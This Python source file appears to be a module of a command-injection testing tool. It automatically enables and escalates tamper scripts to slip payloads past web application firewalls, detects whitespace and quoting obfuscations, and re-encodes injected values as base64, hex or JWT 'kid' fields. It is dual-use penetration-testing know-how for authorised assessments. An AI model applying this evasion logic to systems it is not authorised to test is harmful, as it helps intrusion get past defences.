"""
def waf_evasion_profiles():
  return settings.WAF_EVASION_PROFILE["windows" if settings.TARGET_OS == settings.OS.WINDOWS else "unix"]

# Turn on the tamper scripts that a blocked payload calls for.
def apply_waf_evasion():
  # A status the ordinary request is answered with too says nothing about what a payload holds.
  if str(settings.ORDINARY_ERROR_CODE) in settings.WAF_BLOCK_HTTP_CODES:
    return
  if menu.options.tamper or not waf_evasion_consent():
    return

  profile = waf_evasion_profiles()[settings.WAF_EVASION_TIER]
  menu.options.tamper = profile
  settings.WAF_EVASION_APPLIED = (settings.WAF_EVASION_APPLIED + "," + profile).strip(",")
  # The combination was chosen on purpose here, so the warning about their number does not apply.
  settings.TAMPER_WARNING_SHOWN = True
  info_msg = "Turning on the tamper scripts that suit the target, to get the payload past it."
  settings.print_data_to_stdout(settings.print_info_msg(info_msg))

"""
Step the evasion up a tier, when what is already tampered is still being blocked.
"""
def escalate_waf_evasion(on_block=True):
  if not settings.WAF_EVASION_APPLIED or not settings.WAF_EVASION_CONSENT:
    return False
  # A blocked response is counted, while techniques having run out speaks for itself.
  if on_block:
    settings.WAF_BLOCKS_SINCE_EVASION += 1
    if settings.WAF_BLOCKS_SINCE_EVASION < settings.WAF_ESCALATION_THRESHOLD:
      return False

  profiles = waf_evasion_profiles()
  if settings.WAF_EVASION_TIER + 1 >= len(profiles):
    return False

  settings.WAF_BLOCKS_SINCE_EVASION = 0
  settings.WAF_EVASION_TIER += 1
  profile = profiles[settings.WAF_EVASION_TIER]
  menu.options.tamper = profile
  # The scripts in use are rebuilt from scratch, so the ones being replaced are not kept on.
  settings.MULTI_ENCODED_PAYLOAD = []
  # A whitespace-mutating tamper from the tier being replaced (e.g. 'space2ifs') claims
  # 'WHITESPACES[0]' for itself and keeps it - the new tier's own one (e.g. 'space2htab') only
  # takes that slot when it still holds the plain space, so left alone it just appends behind
  # the stale, still-blocked substitute instead of replacing it.
  settings.WHITESPACES = [settings.SINGLE_WHITESPACE]
  settings.WAF_EVASION_APPLIED = ("chunked," if menu.options.chunked else "") + profile
  settings.WAF_EVASION_ESCALATED = True
  warn_msg = "What is already tampered is still being blocked, so stepping the evasion up a tier."
  settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
  # Said after the reason for it and named the way '--tamper' names its own.
  tamper_scripts(stored_tamper_scripts=False)
  return True

"""
Everything the scripts in use have settled, as it stands now: the ones adopted, the chain they make,
the whitespace they hold, the way a substitution is written and what the payloads print with.

A parameter that is tested after another gives back what the one before it adopted, so a finding
whose output is read at the end - once every parameter has had its turn - would otherwise be read
through payloads written without the very scripts that got it past the target.
"""
def tamper_state():
  return (list(settings.AUTO_TAMPER), list(settings.MULTI_ENCODED_PAYLOAD), list(settings.WHITESPACES),
          settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX, settings.PRINT_WITH_ECHO, dict(settings.TAMPER_SCRIPTS))

# Put back what tamper_state() took, exactly - nothing is re-decided, so nothing is asked again.
def restore_tamper_state(state):
  auto, chain, whitespaces, prefix, suffix, echo, flags = state
  settings.AUTO_TAMPER = list(auto)
  settings.MULTI_ENCODED_PAYLOAD = list(chain)
  settings.WHITESPACES = list(whitespaces)
  settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = prefix, suffix
  settings.PRINT_WITH_ECHO = echo
  settings.TAMPER_SCRIPTS.update(flags)

"""
Where a finding was made: the request that carries its parameter and what was settled for it there.
"""
PLACE_STATE_OPTIONS = ("data", "cookie", "agent", "referer", "host", "header", "headers", "auth_cred", "eval_sink", "web_root")
PLACE_STATE_SETTINGS = ("INJECTION_PLACE", "HTTP_HEADER", "CHECKING_PARAMETER", "COOKIE_INJECTION", "USER_AGENT_INJECTION",
                        "REFERER_INJECTION", "HOST_INJECTION", "CUSTOM_HEADER_INJECTION", "CUSTOM_HEADER_NAME", "CUSTOM_HEADER_VALUE",
                        "USER_DEFINED_POST_DATA", "IGNORE_USER_DEFINED_POST_DATA", "TESTABLE_VALUE", "VALUE_ENCODING", "REPLACE_VALUE",
                        "WEB_ROOT", "CUSTOM_WEB_ROOT", "DEFINED_WEBROOT", "RECHECK_FILE_FOR_EXTRACTION", "CUSTOM_FILENAME", "FILENAME_DIR")

# Taken when an action is held back, since every parameter tested after it rewrites these.
def place_state():
  import copy
  return ([(_, copy.deepcopy(getattr(menu.options, _, None))) for _ in PLACE_STATE_OPTIONS],
          [(_, copy.deepcopy(getattr(settings, _, None))) for _ in PLACE_STATE_SETTINGS])

# Put back what place_state() took.
def restore_place_state(state):
  options, values = state
  for name, value in options:
    setattr(menu.options, name, value)
  for name, value in values:
    setattr(settings, name, value)

# The place held for what is held back now: a running action's own, or one shared by all held back for this parameter.
def held_place_state():
  if settings.ACTIVE_PLACE_STATE is not None:
    return settings.ACTIVE_PLACE_STATE
  current = place_state()
  if settings.PARAMETER_PLACE_STATE is None:
    settings.PARAMETER_PLACE_STATE = current
  else:
    settings.PARAMETER_PLACE_STATE[0][:], settings.PARAMETER_PLACE_STATE[1][:] = current[0], current[1]
  return settings.PARAMETER_PLACE_STATE

# Run a held-back action in the place its finding was made, and leave the run's own place as it was.
def in_place_state(state, action, *args):
  current, active = place_state(), settings.ACTIVE_PLACE_STATE
  restore_place_state(state)
  carry_refreshed_values(current)
  settings.ACTIVE_PLACE_STATE = state
  try:
    return action(*args)
  finally:
    # What the action learned there (where its file is served, say) stays with the place, for what is held back after it.
    learned = place_state()
    state[0][:], state[1][:] = learned[0], learned[1]
    settings.ACTIVE_PLACE_STATE = active
    restore_place_state(current)
    carry_refreshed_values(learned)

# What the run keeps current for itself rather than takes from where a finding sits: a session cookie renewed, credentials given after a 401.
PLACE_REFRESHED_OPTIONS = ("cookie", "auth_cred")

def _carries_marker(value):
  return any(_ in str(value) for _ in (settings.INJECT_TAG, settings.ASTERISK_MARKER, settings.CUSTOM_INJECTION_MARKER_CHAR))

# Take the newer of those from another place, leaving any value that carries an injection marker, on either side, as it is.
def carry_refreshed_values(source):
  newer = dict(source[0])
  for name in PLACE_REFRESHED_OPTIONS:
    value, fresh = getattr(menu.options, name, None), newer.get(name)
    if not value or not fresh or value == fresh:
      continue
    if name == "cookie":
      fresh_pairs = dict((pair.split("=", 1)[0].strip(), pair) for pair in fresh.split(settings.COOKIE_PARAM_DELIMITER) if "=" in pair)
      pairs = []
      for pair in value.split(settings.COOKIE_PARAM_DELIMITER):
        key = pair.split("=", 1)[0].strip() if "=" in pair else None
        taken = fresh_pairs.get(key)
        if taken is not None and not _carries_marker(pair) and not _carries_marker(taken):
          # Kept with this pair's own leading whitespace, so the cookie reads as it was written.
          pair = pair[:len(pair) - len(pair.lstrip())] + taken.strip()
        pairs.append(pair)
      setattr(menu.options, name, settings.COOKIE_PARAM_DELIMITER.join(pairs))
    elif not _carries_marker(value) and not _carries_marker(fresh):
      setattr(menu.options, name, fresh)

"""
Take back every tamper script this run adopted on its own, leaving the ones '--tamper' named.

Rebuilt from scratch rather than removed one by one, the way an evasion tier that replaces another
is: a whitespace-mutating script holds 'WHITESPACES[0]' for as long as it is in use, and dropping
the script without putting the plain space back leaves every payload built afterwards carrying a
substitute nothing is applying any more.
"""
def drop_auto_tampers():
  """
  The whitespace a parameter was proved through is put back behind the plain space as well.

  'confirm_boundary' moves whatever worked to the front of the list, which is worth leading with for
  the rest of that parameter and worth nothing on the next one - left there, every parameter after
  it is asked through a substitute the target may well have filtered before the plain space is tried
  at all. Put back, the next parameter starts from the plain space as this one did.
  """
  if settings.WHITESPACES and settings.WHITESPACES[0] != settings.SINGLE_WHITESPACE and \
     not (settings.USER_APPLIED_TAMPER or menu.options.tamper) and not settings.LOAD_SESSION:
    settings.WHITESPACES = [settings.SINGLE_WHITESPACE]
  if not settings.AUTO_TAMPER:
    return
  for name in settings.AUTO_TAMPER:
    if name in settings.TAMPER_SCRIPTS:
      settings.TAMPER_SCRIPTS[name] = False
  settings.AUTO_TAMPER = []
  settings.MULTI_ENCODED_PAYLOAD = []
  settings.WHITESPACES = [settings.SINGLE_WHITESPACE]
  tamper_scripts(stored_tamper_scripts=True)

"""
Tamper script checker
"""
def tamper_scripts(stored_tamper_scripts):
  # A stored session may still name the scripts by their old names, as may the command line.
  absorb_encoding_tampers()
  if menu.options.tamper or settings.AUTO_TAMPER:
    provided_scripts = validate_tamper_scripts()
    priorities = {}
    for script in provided_scripts:
      # Announced where it is loaded, not every time the list is read back: a pass that adopts one
      # more script re-reads the ones already in use, and saying so again reads as the same script
      # being loaded over and over.
      newly_loaded = script not in settings.MULTI_ENCODED_PAYLOAD
      if newly_loaded:
        settings.MULTI_ENCODED_PAYLOAD.append(script)
      if not stored_tamper_scripts and newly_loaded:
        info_msg = "Loading tamper module '" + script + "'."
        settings.print_data_to_stdout(settings.print_info_msg(info_msg))
      try:
        module = importlib.import_module(tamper_module_path(script))
      except Exception as err:
        err_msg = "Unable to import the tamper module '" + script + "' (" + str(err).strip() + ")."
        settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
        raise SystemExit(settings.EXIT_FAILURE)
      if not hasattr(module, "__tamper__"):
        err_msg = "Missing variable '__tamper__' "
        err_msg += "in tamper script '" + script + "'."
        settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
        raise SystemExit(settings.EXIT_FAILURE)
      priorities[script] = getattr(module, "__priority__", settings.PRIORITY.NORMAL)
      warn_msg = module.dependencies() if hasattr(module, "dependencies") else None
      if warn_msg:
        # Always warn and drop incompatible scripts, including resumed techniques.
        settings.print_once(warn_msg)
        if script in settings.MULTI_ENCODED_PAYLOAD:
          settings.MULTI_ENCODED_PAYLOAD.remove(script)
      elif hasattr(module, "declare"):
        """
        A script that changes how a payload is put together rather than how it reads says so now,
        while the scripts are being settled - not when it first rewrites something.

        Said then, the choice arrives one payload late: the builders read it as they build, so the
        first payload of every boundary is put together the old way and only the ones after it
        carry the script at all. Which is the one payload a target is first judged on.
        """
        module.declare()

    # Respect each tamper script's declared execution tier; offer to auto-sort conflicting --tamper order.
    current_order = [script for script in settings.MULTI_ENCODED_PAYLOAD if script in priorities]
    sorted_order = sorted(current_order, key=lambda script: -priorities[script])
    if current_order != sorted_order:
      # Asked only of the order the user wrote: the scripts this run adopted itself are put in place without a question.
      user_order = [script for script in current_order if script not in settings.AUTO_TAMPER]
      resolve = True
      if user_order != sorted(user_order, key=lambda script: -priorities[script]):
        if settings.TAMPER_ORDER_CHOICE is None:
          warn_msg = "It appears that you have mixed the order of the provided tamper scripts. "
          warn_msg += "Do you want to auto resolve this? [Y/n] "
          settings.TAMPER_ORDER_CHOICE = common.read_input(warn_msg, default="Y", check_batch=True).lower() != "n"
        resolve = settings.TAMPER_ORDER_CHOICE
      if resolve:
        settings.MULTI_ENCODED_PAYLOAD = sorted_order + [script for script in settings.MULTI_ENCODED_PAYLOAD if script not in priorities]

    # Using too many tamper scripts is usually not a good idea. :P
    #
    # Counted over the ones '--tamper' named, not the ones this run reached for behind a filter: the
    # advice is to drop a script, which is only advice where choosing them was the user's to make.
    # Said against a combination commix put together itself, it reads as a warning about a decision
    # they did not take and cannot act on.
    user_scripts = [script for script in provided_scripts if script not in settings.AUTO_TAMPER]
    warn_needed = False
    if len(user_scripts) >= 3 and not settings.LOAD_SESSION:
      warn_msg = "Using too many tamper scripts "
      warn_needed = True
    elif len([x for x in user_scripts if any(y in x for y in ["nested", "doublequotes"])]) == 2 and not settings.LOAD_SESSION:
      warn_needed = True
      warn_msg = "The combination of the provided tamper scripts "
    if warn_needed and not settings.TAMPER_WARNING_SHOWN:
      settings.TAMPER_WARNING_SHOWN = True
      warn_msg += "is not a good idea (may cause false positive / negative results)."
      settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

  # What the payloads print with follows the script that trades the two names rather than being
  # remembered from when it was taken up. A script is dropped again where the target turns out not
  # to meet what it asks of it, and the ones commix reached for itself are given back between one
  # parameter and the next - and either way what was remembered went on printing with 'echo' for
  # payloads nothing was asking it of, on a run whose scripts no longer said so.
  settings.PRINT_WITH_ECHO = settings.PRINTF_TO_ECHO_TAMPER in settings.MULTI_ENCODED_PAYLOAD

"""
Enable a tamper script by name, skipping duplicates.
"""
def _enable_tamper_script(tamper_name):
  if settings.TAMPER_SCRIPTS[tamper_name]:
    return
  provided = option_list(menu.options.tamper.lower()) if menu.options.tamper else []
  if tamper_name in provided or tamper_name in settings.AUTO_TAMPER:
    return
  settings.AUTO_TAMPER.append(tamper_name)

"""
Check for modified whitespaces.
"""
def whitespace_check(payload):

  present = []
  # As they appear in a payload now: written out, and encoded only on the way to the wire.
  whitespaces = ["${IFS}", "+", "\t", "\v", " "]
  for whitespace in whitespaces:
    if whitespace in payload:
      present.append(whitespace)

  # Enable the "space2ifs" tamper script.
  if "${IFS}" in present:
    _enable_tamper_script('space2ifs')
    settings.WHITESPACES[0] = "${IFS}"

  # Enable the "space2plus" tamper script.
  elif "+" in present and payload.count("+") >= 2:
    _enable_tamper_script('space2plus')
    settings.WHITESPACES[0] = "+"

  # Enable the "space2htab" tamper script.
  elif "\t" in present:
    _enable_tamper_script('space2htab')
    settings.WHITESPACES[0] = "\t"

  # Enable the "space2vtab" tamper script.
  elif "\v" in present:
    _enable_tamper_script('space2vtab')
    settings.WHITESPACES[0] = "\v"

  # Default whitespace
  else :
    settings.WHITESPACES[0] = "%20"

  # Enable the "multiplespaces" tamper script.
  count_spaces = payload.count(settings.WHITESPACES[0])
  if count_spaces > 15:
    if not settings.TAMPER_SCRIPTS['multiplespaces']:
      _enable_tamper_script('multiplespaces')
      settings.WHITESPACES[0] = settings.WHITESPACES[0] * int(count_spaces / 2)

"""
Check for symbols (i.e. "`", "^", "$@" etc) between the characters of the generated payloads.
"""
def other_symbols(payload):
  # Implemented check to replace each character in a user-supplied OS command with a random case.
  if payload.count("|tr \"[A-Z]\" \"[a-z]\"") >= 1 and settings.TARGET_OS != settings.OS.WINDOWS:
    _enable_tamper_script('randomcase')

  # Check for reversed (characterwise) user-supplied operating system commands.
  if payload.count("|rev") >= 1 and settings.TARGET_OS != settings.OS.WINDOWS:
    _enable_tamper_script('rev')

  # Check for (multiple) backticks (instead of "$()") for command substitution on the generated payloads.
  if payload.count("`") >= 2 and settings.TARGET_OS != settings.OS.WINDOWS:
    _enable_tamper_script('backticks')

  # Check for caret symbol
  if payload.count("^") >= 10:
    _enable_tamper_script('caret')

  # Check for dollar sign followed by an at-sign
  if payload.count("$@") >= 10 and settings.TARGET_OS != settings.OS.WINDOWS:
    _enable_tamper_script('dollaratsigns')

  # Check for uninitialized variable
  if len(re.findall(r'\${.*?}', payload)) >= 10 and settings.TARGET_OS != settings.OS.WINDOWS:
    _enable_tamper_script('uninitializedvariable')

  # Check for environment variable value variable
  if payload.count("${PATH%%u*}") + payload.count(settings.SLASH_EXPANSION) >= 2 and settings.TARGET_OS != settings.OS.WINDOWS:
    _enable_tamper_script('slash2env')

"""
Check for (multiple) added back slashes between the characters of the generated payloads.
"""
def check_backslashes(payload):
  # Check for single quotes
  if payload.count("\\") >= 15 and settings.TARGET_OS != settings.OS.WINDOWS:
    _enable_tamper_script('backslashes')

"""
Check for quotes in the generated payloads.
"""
def check_quotes(payload):
  # Check for double quotes around of the generated payloads.
  if payload.endswith("\"") and settings.TARGET_OS != settings.OS.WINDOWS:
    _enable_tamper_script('nested')

  # Check for (multiple) added double-quotes between the characters of the generated payloads.
  if payload.count("\"") >= 10 and settings.TARGET_OS != settings.OS.WINDOWS:
    _enable_tamper_script('doublequotes')

  # Check for (multiple) added single-quotes between the characters of the generated payloads.
  if payload.count("''") >= 10 and settings.TARGET_OS != settings.OS.WINDOWS:
    _enable_tamper_script('singlequotes')

"""
Charset matches alone do not prove encoding; require a mostly printable decoded result to confirm a real encoding.
"""
def decoded_text_is_plausible(text):
  if not text:
    return False
  printable = sum(1 for char in text if char in string.printable and char not in "\x0b\x0c")
  return printable / len(text) >= settings.ENCODING_PLAUSIBILITY_RATIO

"""
What a value is written in, where it is written in anything at all.

Answered as the alphabet and the padding it was found with, not merely as "base64", because what is
sent back has to be written the same way: a value that arrived in the URL-safe alphabet and comes
back in the standard one is a value the target no longer recognises.

A value counts as encoded only where decoding it and writing it out again gives back exactly what
arrived, and where what came out reads as text. Anything less takes a word that happens to be
spellable in the alphabet - 'deadbeef', 'password' - for an encoded one.
"""
def recognise_encoding(value):
  value = (value or "").strip()
  if len(value) < settings.ENCODING_MIN_LENGTH:
    return None

  # Hexadecimal, which is the narrower shape: every character a digit, and two of them per byte.
  if re.match(settings.HEX_RECOGNITION_REGEX, value):
    body = value[2:] if value[:2].lower() == "0x" else value
    if len(body) % 2 == 0:
      try:
        decoded = bytearray.fromhex(body).decode(settings.DEFAULT_CODEC)
      except (ValueError, UnicodeDecodeError):
        decoded = None
      if decoded and decoded_text_is_plausible(decoded):
        return {"codec": "hex", "upper": body.upper() == body and body.lower() != body,
                "prefixed": value[:2].lower() == "0x"}
    return None

  # Base64, in either alphabet and with the padding it happened to carry.
  urlsafe = "-" in value or "_" in value
  alphabet = settings.BASE64_URLSAFE_RECOGNITION_REGEX if urlsafe else settings.BASE64_RECOGNITION_REGEX
  if not re.match(alphabet, value):
    return None
  """
  Padding is only known to be dropped where the length says it must have been: a value that is a
  whole number of groups long needed none in the first place, and writing the next one out without
  it is how a target that pads is handed something it does not recognise.
  """
  padded = value.endswith("=") or len(value) % 4 == 0
  body = value.rstrip("=")
  # A length one past a whole group cannot be base64, padded back or not.
  if len(body) % 4 == 1:
    return None
  try:
    raw = base64.urlsafe_b64decode(body + "=" * (-len(body) % 4)) if urlsafe \
          else base64.b64decode(body + "=" * (-len(body) % 4))
    decoded = raw.decode(settings.DEFAULT_CODEC)
  except Exception:
    return None
  if "\\x" in decoded or not decoded_text_is_plausible(decoded):
    return None
  description = {"codec": "base64", "urlsafe": urlsafe, "padded": padded}
  # Written out again the way it arrived: where that is not what arrived, it was never encoded.
  if apply_encoding(decoded, description) != value:
    return None
  return description

"""
The encoding named with '--param-encoding', as the value it is named for actually carries it.

The name settles the alphabet; the padding and the case are read off the value itself, so that a
parameter written one way is not answered in another.
"""
def encoding_from_name(name, value):
  name = (name or "").strip().lower()
  value = value or ""
  if name == settings.ENCODING_JWT_KID:
    token = (jwt_audit.find(value) or [value])[0]
    data = jwt_audit.parse(token)
    # Only a token that names a 'kid' carries anything here - the rest of it is kept as it arrived.
    if not data or "kid" not in data["header"]:
      return None
    before, _, after = value.partition(token)
    return {"codec": "jwt-kid", "header": data["header"], "token": token, "before": before, "after": after}
  if name == settings.ENCODING_HEX:
    body = value[2:] if value[:2].lower() == "0x" else value
    return {"codec": "hex", "upper": body.upper() == body and body.lower() != body,
            "prefixed": value[:2].lower() == "0x"}
  if name in (settings.ENCODING_BASE64, settings.ENCODING_BASE64_SAFE):
    urlsafe = name == settings.ENCODING_BASE64_SAFE
    # The URL-safe alphabet is written without padding; the standard one keeps whatever it needs.
    padded = False if urlsafe else (value.endswith("=") or len(value.rstrip("=")) % 4 == 0)
    return {"codec": "base64", "urlsafe": urlsafe, "padded": padded}
  return None

"""
What '--param-encoding' was given, as a parameter-to-encoding map.

Written either as one encoding for every parameter tested, or as the parameters that carry one
named each with their own.
"""
def parse_param_encoding():
  given = (menu.options.param_encoding or "").strip()
  if not given:
    return
  settings.PARAMETER_ENCODINGS = {}
  settings.PARAMETER_ENCODING_DEFAULT = None
  for entry in re.split(settings.PARAMETER_SPLITTING_REGEX, given):
    entry = entry.strip()
    if not entry:
      continue
    name, separator, encoding = entry.partition("=")
    if not separator:
      name, encoding = "", name
    encoding = encoding.strip().lower()
    if encoding not in settings.SUPPORTED_PARAMETER_ENCODINGS:
      err_msg = "You specified an invalid value '" + encoding + "' for the option '--param-encoding'. "
      err_msg += "The value must be one of " + ", ".join("'" + _ + "'" for _ in settings.SUPPORTED_PARAMETER_ENCODINGS) + "."
      settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
      raise SystemExit(settings.EXIT_FAILURE)
    if name:
      settings.PARAMETER_ENCODINGS[name.strip()] = encoding
    else:
      settings.PARAMETER_ENCODING_DEFAULT = encoding

"""
An encoding asked for as a tamper script is the same thing said the way it used to be said.

'base64encode' and 'hexencode' wrote the payload out encoded and left the value it was appended to
alone, which only ever worked where the two happened to decode as one. Taken here as what they were
reaching for - the value is carried in that encoding - and answered that way for every parameter
tested, which is what naming a tamper meant.
"""
def absorb_encoding_tampers():
  given = menu.options.tamper or ""
  if not given:
    return
  kept = []
  absorbed = None
  for script in option_list(given):
    name = script.strip().lower()
    if name in settings.ENCODING_TAMPER_SCRIPTS:
      absorbed = settings.ENCODING_TAMPER_SCRIPTS[name]
    elif script.strip():
      kept.append(script.strip())
  if absorbed is None:
    return
  menu.options.tamper = ",".join(kept) if kept else None
  warn_msg = "The value's encoding is no longer given as a tamper script. "
  if menu.options.param_encoding:
    warn_msg += "Carrying on with what '--param-encoding' names."
  else:
    settings.PARAMETER_ENCODING_DEFAULT = absorbed
    warn_msg += "Carrying on as '--param-encoding=" + absorbed + "'."
  settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

"""
The encoding a parameter was said to carry, where one was named for it.
"""
def named_encoding(parameter, value):
  encoding = settings.PARAMETER_ENCODINGS.get(parameter, settings.PARAMETER_ENCODING_DEFAULT)
  return encoding_from_name(encoding, value) if encoding else None

"""
A payload written out in the encoding the parameter carries, ready for the wire.

The payload writes its spaces the way a carrier that percent-decodes them wants; a value the target
reads back out of base64 or hex is not percent-decoded, so they go back to being spaces before it
is written out - otherwise the command the target runs is full of '%20' where its spaces were.
"""
def apply_value_encoding(payload):
  if not settings.VALUE_ENCODING:
    return payload
  warn_decoded_sequences(payload)
  return apply_encoding(_urllib.parse.unquote(payload), settings.VALUE_ENCODING)

"""
Write a value out the way the one it stands in for was written.
"""
def apply_encoding(value, description):
  if not description:
    return value
  if description.get("codec") == "jwt-kid":
    return description.get("before", "") + jwt_audit.rewrite_kid(description.get("token") or "", value) + description.get("after", "")
  if description.get("codec") == "hex":
    body = value.encode(settings.DEFAULT_CODEC, errors=settings.RAW_BYTE_HANDLER).hex()
    if description.get("upper"):
      body = body.upper()
    return ("0x" + body) if description.get("prefixed") else body
  raw = value.encode(settings.DEFAULT_CODEC, errors=settings.RAW_BYTE_HANDLER)
  encoded = base64.urlsafe_b64encode(raw) if description.get("urlsafe") else base64.b64encode(raw)
  encoded = encoded.decode(settings.DEFAULT_CODEC)
  return encoded if description.get("padded") else encoded.rstrip("=")

# What a value written in a known encoding stands for.
def strip_encoding(value, description):
  if not description:
    return value
  if description.get("codec") == "jwt-kid":
    data = jwt_audit.parse((jwt_audit.find(value) or [value])[0])
    return str(data["header"].get("kid", "")) if data else value
  if description.get("codec") == "hex":
    body = value[2:] if description.get("prefixed") else value
    return bytearray.fromhex(body).decode(settings.DEFAULT_CODEC)
  body = value.rstrip("=")
  padded = body + "=" * (-len(body) % 4)
  raw = base64.urlsafe_b64decode(padded) if description.get("urlsafe") else base64.b64decode(padded)
  return raw.decode(settings.DEFAULT_CODEC)

"""
Check for applied (hex / b64) encoders.
"""
def check_encoders(payload):
  """
  Whether the value the parameter carries is written in an encoding, and if it is, the run is told
  to speak it: the value is read back as what it stands for, and every value sent from here on is
  written out the same way - alphabet, padding and all.
  """
  description = recognise_encoding(payload)
  if not description:
    return payload, ""

  encoded_with = description["codec"]
  while True:
    message = "The value appears to already be " + encoded_with + "-encoded. "
    message += "Do you want " + settings.APPLICATION + " to keep it that way? [Y/n] "
    answer = common.read_input(message, default="Y", check_batch=True)
    if answer in settings.CHOICE_YES:
      break
    elif answer in settings.CHOICE_NO:
      if settings.VERBOSITY_LEVEL != 0:
        debug_msg = "Leaving the value as it was given."
        settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
      return payload, ""
    elif answer in settings.CHOICE_QUIT:
      raise SystemExit()
    else:
      common.invalid_option(answer)

  try:
    decoded = strip_encoding(payload, description)
  except Exception:
    return payload, ""
  settings.VALUE_ENCODING = description
  if settings.VERBOSITY_LEVEL != 0:
    debug_msg = "The value stands for '" + decoded + "'."
    settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
  return decoded, encoded_with

"""
Recognise the payload.
"""
def recognise_payload(payload):
  if "usleep" in payload and settings.TARGET_OS != settings.OS.WINDOWS:
    _enable_tamper_script('sleep2usleep')

  elif "timeout" in payload:
    _enable_tamper_script('sleep2timeout')

  return check_encoders(payload)
  
"""
Restore stored payloads and tampers as-is when resuming a session; skip re-detection and prompts.

Where the session recorded the tamper state the finding was made with, that state is put back as it
was: read off the payload instead, a substitution left in force without its script, or a plain space,
reads as something else and the replay is asked differently from the finding. A session that never
recorded one is read off the payload as before.
"""
def check_for_stored_tamper(payload):
  for name in ("WHITESPACES", "AUTO_TAMPER", "TAMPER_SCRIPTS", "MULTI_ENCODED_PAYLOAD", "CMD_SUB_PREFIX", "CMD_SUB_SUFFIX", "PRINT_WITH_ECHO"):
    remember_before_replay(settings, name)
  state = settings.STORED_TAMPER_STATE
  if state is None:
    whitespace_check(payload)
    other_symbols(payload)
    check_backslashes(payload)
    check_quotes(payload)
    tamper_scripts(stored_tamper_scripts=True)
    return
  provided = option_list(menu.options.tamper.lower()) if menu.options.tamper else []
  settings.AUTO_TAMPER = [_ for _ in state.get("auto") or [] if _ in settings.TAMPER_SCRIPTS and _ not in provided]
  for name in settings.AUTO_TAMPER:
    settings.TAMPER_SCRIPTS[name] = True
  settings.MULTI_ENCODED_PAYLOAD = []
  tamper_scripts(stored_tamper_scripts=True)
  # Set after the scripts are loaded, since a script settles its own when it is.
  settings.WHITESPACES[0] = state.get("whitespace") or settings.SINGLE_WHITESPACE
  settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX = state.get("substitution") or settings.NESTING_SUBSTITUTION

"""
The tamper state a finding is made with, as the session records it.
"""
def finding_tamper_state():
  return json.dumps({"whitespace": settings.WHITESPACES[0], "auto": list(settings.AUTO_TAMPER),
                     "substitution": [settings.CMD_SUB_PREFIX, settings.CMD_SUB_SUFFIX]}, sort_keys=True)

"""
Keep what replaying a stored finding is about to replace, once per parameter, so the parameter after
it starts from what the run had rather than from what the stored row brought in.
"""
def remember_before_replay(owner, name):
  key = (id(owner), name)
  if key not in settings.REPLAYED_STATE_PRIOR:
    import copy
    settings.REPLAYED_STATE_PRIOR[key] = (owner, copy.deepcopy(getattr(owner, name, None)))

"""
Put back what the last parameter's replay replaced.
"""
def put_back_replayed_state():
  for (_, name), (owner, value) in settings.REPLAYED_STATE_PRIOR.items():
    setattr(owner, name, value)
  settings.REPLAYED_STATE_PRIOR = {}
  settings.STORED_TAMPER_STATE = None

"""
Run a tamper script's tamper(), turning an exception or a non-string return value into a clean error instead of crashing raw or corrupting the payload.
"""
def _apply_tamper(script_name, module, payload):
  try:
    result = module.tamper(payload)
  except Exception as err:
    err_msg = "Tamper script '" + script_name + "' raised an unhandled error (" + str(err) + ")."
    settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
    raise SystemExit(settings.EXIT_FAILURE)
  if not isinstance(result, str):
    err_msg = "Tamper script '" + script_name + "' returned an invalid payload type ('" + type(result).__name__ + "')."
    settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
    raise SystemExit(settings.EXIT_FAILURE)
  return result

"""
Apply tampers in dependency order across groups, preserving the user's --tamper order within each group.
"""
def perform_payload_modification(payload):
  try:
    settings.RAW_PAYLOAD = payload.replace(settings.WHITESPACES[0], settings.SINGLE_WHITESPACE)
  except IndexError:
    settings.RAW_PAYLOAD = payload

  for script in list(settings.MULTI_ENCODED_PAYLOAD):
    if script == 'xforwardedfor':
      continue
    module = importlib.import_module(tamper_module_path(script))
    payload = _apply_tamper(script, module, payload)

  dashless_leftover_note(payload)
  printer_leftover_note(payload)
  return payload

"""
A payload still naming the printer the run traded away, said once.

Trading 'printf' for 'echo' settles how the builders print, and a reading written by one script can
still be rewritten by another into one that names it again - the byte taken down a pipe without a
'-' is read with 'printf' by name, whichever printer the run settled on. Read off what was built
rather than off a list of which scripts do that, so a combination nobody thought of is caught by
the same reading, and a target refusing the name answers such a payload as it answers a parameter
that was never injectable.
"""
def printer_leftover_note(payload):
  if settings.PRINTER_LEFTOVER_NOTICE_GIVEN or not settings.PRINT_WITH_ECHO:
    return
  if settings.TARGET_OS == settings.OS.WINDOWS or "printf" not in payload:
    return
  opening, closing = settings.PAYLOAD_EDGES if settings.PAYLOAD_EDGES else ("", "")
  body = payload[len(opening):len(payload) - len(closing)] if opening or closing else payload
  if "printf" not in body:
    return
  settings.PRINTER_LEFTOVER_NOTICE_GIVEN = True
  warn_msg = "The payload still names 'printf', which this run traded for 'echo', so a target "
  warn_msg += "refusing that name answers it as not injectable."
  settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

"""
What the dashless script could not reach, named once a run.

It rewrites what a payload's own comparisons and readings are written with, and nothing else. A '-'
belonging to something else goes out as it stands: an option 'ping' has no other way of taking, the
arithmetic inside an 'awk' program, the ':-' of a defaulted expansion, the command the run was asked
to execute. Checked against what was actually built rather than against a list of which scripts
conflict, so a combination nobody thought of is caught by the same reading - and a target that
strips the character answers such a payload exactly as it answers a parameter that was never
injectable, which is worth telling apart from a finding that would not confirm.
"""
def dashless_leftover_note(payload):
  if (settings.DASHLESS_LEFTOVER_NOTICE_GIVEN or settings.TARGET_OS == settings.OS.WINDOWS
      or settings.DASHLESS_TAMPER not in settings.MULTI_ENCODED_PAYLOAD):
    return
  # The injected part alone: a '-' in the value the parameter already carried is the target's own.
  opening, closing = settings.PAYLOAD_EDGES if settings.PAYLOAD_EDGES else ("", "")
  body = payload[len(opening):len(payload) - len(closing)] if opening or closing else payload
  carries = re.search(r"\S*-\S*", body)
  if not carries:
    return
